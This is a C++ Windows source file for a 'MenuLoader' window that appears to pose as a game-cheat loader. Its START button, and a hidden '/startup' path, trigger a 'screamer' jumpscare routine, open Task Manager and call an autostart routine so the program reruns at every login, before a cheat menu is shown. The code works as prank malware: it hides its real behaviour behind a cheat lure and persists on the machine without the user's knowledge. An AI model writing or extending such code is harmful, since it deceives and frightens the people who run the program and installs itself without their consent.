#include <windows.h>
#include <dwmapi.h>
#include <commctrl.h>
#include <string>
#include "screamer.h"
#include "cheat_menu.h"
#include "autostart.h"

#pragma comment(lib, "dwmapi.lib")
#pragma comment(lib, "comctl32.lib")
#pragma comment(linker, "/SUBSYSTEM:WINDOWS")

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_CREATE: {
            DWM_BLURBEHIND bb = {0};
            bb.dwFlags = DWM_BB_ENABLE | DWM_BB_BLURREGION;
            bb.fEnable = TRUE;
            bb.hRgnBlur = CreateRectRgn(0, 0, -1, -1);
            DwmEnableBlurBehindWindow(hwnd, &bb);

            HWND hStart = CreateWindowEx(0, L"BUTTON", L"START", 
                WS_CHILD | WS_VISIBLE | BS_PUSHBUTTON,
                300, 250, 200, 80, hwnd, (HMENU)1, NULL, NULL);
                
            HFONT hFont = CreateFont(30, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, 
                DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, 
                DEFAULT_QUALITY, DEFAULT_PITCH | FF_SWISS, L"Arial");
            SendMessage(hStart, WM_SETFONT, (WPARAM)hFont, TRUE);
            break;
        }
        case WM_COMMAND: {
            if (LOWORD(wParam) == 1) {
                DestroyWindow(hwnd);
                StartScreamer(); 
                system("start taskmgr.exe");
                SetAutostart();
                ShowCheatMenu();
            }
            break;
        }
        case WM_DESTROY:
            PostQuitMessage(0);
            break;
        default:
            return DefWindowProc(hwnd, msg, wParam, lParam);
    }
    return 0;
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    if (strstr(lpCmdLine, "/startup") != NULL) {
        Sleep(5000);
        StartScreamer();
        SetAutostart();
        ShowCheatMenu();
        return 0;
    }

    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.lpszClassName = L"MenuLoaderClass";
    wc.hbrBackground = (HBRUSH)CreateSolidBrush(RGB(20, 20, 20));
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassW(&wc);

    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_LAYERED, L"MenuLoaderClass", L"MenuLoader", 
        WS_POPUP | WS_VISIBLE, 
        (GetSystemMetrics(SM_CXSCREEN) - 800) / 2, (GetSystemMetrics(SM_CYSCREEN) - 600) / 2, 
        800, 600, NULL, NULL, hInstance, NULL);

    SetLayeredWindowAttributes(hwnd, 0, 255, LWA_ALPHA);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return msg.wParam;
}
